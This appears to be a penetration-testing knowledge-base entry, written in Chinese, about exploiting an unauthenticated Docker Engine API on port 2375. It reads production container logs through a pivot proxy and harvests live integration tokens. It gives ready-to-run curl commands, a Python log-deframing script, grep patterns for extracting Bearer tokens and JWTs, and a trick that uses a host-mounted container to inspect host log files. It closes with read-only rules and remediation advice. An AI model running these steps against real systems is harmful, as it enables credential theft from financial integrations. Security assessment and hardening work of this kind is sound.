# Docker Engine API 2375 未授权 → GET /containers/{id}/logs 直读未脱敏生产日志

> 定位：与 kb 521 / 766 / 769 同源但**不同原语**。那三条分别要新建特权容器、exec、nsenter；
> 本条只发 `GET /containers/{id}/logs`，不执行任何命令、不产生新容器，噪声最低，
> 拿到的还是容器**正在打印的实时集成令牌**（比配置文件里的静态口令更新）。

## 适用面
- dockerd 监听 `0.0.0.0:2375`，无 TLS/认证（`curl /version` 无凭据 200）。
- 容器用默认 `json-file` 日志驱动。
- 容器内应用把「发往上游机构（监管/清算/支付/征信）的完整 HTTP 请求」连同
  `Authorization` 头一起 print 到 stdout —— 自己写 curl 调用、或框架开了 verbose/请求日志，
  都会这样漏。这类集成容器是重灾区。

## 1) 判活 + 选容器
```bash
curl -sS -m 8 -x http://<PIVOT>:3128 http://<DOCKER>:2375/version
# 200 {"Platform":...,"Version":"29.7.2","ApiVersion":"1.55"}，无 Authorization 亦可 → 成立

curl -sS -x http://<PIVOT>:3128 'http://<DOCKER>:2375/containers/json?all=1' \
 | python3 -c 'import sys,json
for c in json.load(sys.stdin):
    print(c["Id"][:12], "|", c["Names"][0], "|", c["Image"], "|", c["State"])'
```
优先挑 `State=running`、名字/镜像与「prod / integracion / batch / pai / liquidador」相关的容器。

## 2) 取日志（关键：非 TTY 容器的输出是多路复用帧，必须解帧）
```bash
CID=<容器ID或名字>
curl -sS -x http://<PIVOT>:3128 -D hdr.txt -o logs.bin \
  "http://<DOCKER>:2375/containers/$CID/logs?stdout=1&stderr=1&timestamps=1&tail=20"

python3 - <<'PY'
b = open('logs.bin','rb').read(); out=[]; i=0
while i+8 <= len(b) and b[i] in (0,1,2):
    n = int.from_bytes(b[i+4:i+8], 'big'); out.append(b[i+8:i+8+n]); i += 8+n
print((b''.join(out) if out else b).decode('utf-8','replace'))
PY
```
帧格式：`[1B 流类型 0=stdin/1=stdout/2=stderr][3B 0][4B 大端长度][payload]`。

### 实测命中形态（值已脱敏）
```
2026-11-09T03:38:48.xxxZ  curl --location --request GET
  'https://api.<regulator>.sfa/<svc>/v1/saldos/saldoactual?CodigoEspecie=USD'
  --header 'Authorization: Bearer eyJhbGciOiJSUzI1NiIs...<REDACTED>'
2026-11-09T03:38:48.xxxZ  --> Usando TruststorePath: '/etc/docker/parametros/<svc>/truststore.jks' <--
2026-11-09T03:38:48.xxxZ  Codigo Respuesta: 503 / Response: {"mensaje":"Servicio no disponible","tipoRespuesta":"Negocio"}
2026-11-09T03:38:49.xxxZ  Codigo Respuesta: 429 / Response: API calls quota exceeded! maximum admitted 1 per 30m.
```
JWT payload 可离线解出 `sub=<服务账号>`、`entity code=<机构码>`、`aud=<受众>`，无需对上游发任何请求。

## 3) 批量收割（限窗，别把 7GB 拉回本地）
```bash
curl -sS -x http://<PIVOT>:3128 -o w.bin \
  "http://<DOCKER>:2375/containers/$CID/logs?stdout=1&stderr=1&timestamps=1&tail=200000"
# 解帧得到 w.log 后：
grep -aoE 'Authorization: *Bearer +[A-Za-z0-9._-]{20,}' w.log | sort -u
grep -aoE 'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]+' w.log | sort -u
grep -aoE 'Codigo Respuesta: *[0-9]{3}' w.log | sort | uniq -c
grep -aoE '(Truststore|Keystore)Path: *[^ '"'"']+' w.log | sort -u
```
`Codigo Respuesta` 的 429/503 分布还能直接反映上游限速策略与可用性（本例 200×1 / 429×7 / 503×8，
跨度 4 个月，说明该集成长期未成功）。

## 4) 证明「未脱敏 + 未轮转」（HEAD archive，只读元数据，不下载文件）
```bash
# 先拿 LogPath
curl -sS -x http://<PIVOT>:3128 "http://<DOCKER>:2375/containers/$CID/json" \
 | python3 -c 'import sys,json;print(json.load(sys.stdin)["LogPath"])'
# 用一个有宿主 bind 的容器做透视点 stat 该文件
curl -sS -X HEAD -x http://<PIVOT>:3128 \
  "http://<DOCKER>:2375/containers/<HOST_MOUNT_CID>/archive?path=/host/var/lib/docker/containers/<ID>/<ID>-json.log"
# 取响应头 X-Docker-Container-Path-Stat（base64 JSON，含 size/mtime/mode）：
python3 -c "import base64,json,sys;s=sys.argv[1];print(json.loads(base64.b64decode(s+'='*(-len(s)%4))))" '<头值>'
# size=8349166584（7.78GB）→ 未配置 max-size/max-file，单文件无限增长（磁盘耗尽风险）
```

## 5) 判据
- `/version` 无凭据 200 且含 ApiVersion；
- `/logs` 200，解帧后出现 `Authorization: Bearer`、明文口令/API Key、或上游完整响应体；
- archive 头里的 size 达 GB 级 → 同时证明持久化未脱敏与未轮转。
三者齐 = info-leak 成立（本案 severity=medium：离线可取的实时集成令牌 + 上下游清算报文）。

## 6) 失败排查
| 现象 | 原因 / 处理 |
|---|---|
| `/version` 401/403 | 开了 TLS 或 auth → 不是本漏洞 |
| 400 `client version too new` | 路径加 `/v1.<ApiVersion>` 前缀 |
| 404 `No such container` | 用 `/containers/json?all=1` 的真实 Id；12 位短 ID 也认 |
| 200 但 body 乱码 | 多路复用帧未剥离（见 2） |
| 200 空 body | tail 太小/该时段无输出；改 `tail=` 或加 `since=<epoch>` |
| 只有 Started/Listening 之类 | 该容器不 print 请求，换容器或走 kb 766 读配置文件 |
| 本地磁盘被写满 | 严禁 `follow=1` 裸拉，必须 `tail`/`since` 限窗 |
| Squid 403 ERR_ACCESS_DENIED | 改 `http://` 直转（不走 CONNECT） |

## 7) 只读纪律
只发 GET/HEAD；不 exec、不 create/start/stop/rm；不把日志内容原样外传，令牌落盘前先脱敏；
拿到 JWT 后仅在本地 decode 判型，**不要**为了「验证」直接拿去打上游机构接口（那属另一阶段且需授权）。

## 8) 修复建议
1. 关掉 `0.0.0.0:2375`：改 unix socket，或 2376 + 客户端证书，网络层封禁 2375。
2. `daemon.json` 配 `log-opts: {"max-size":"100m","max-file":"5"}` 强制轮转。
3. 应用侧禁止把 `Authorization` 头与上游响应体写进 stdout，只记 traceId/状态码。
4. 轮换日志中出现过的全部集成令牌，并核查上游访问日志确认是否被第三方取用。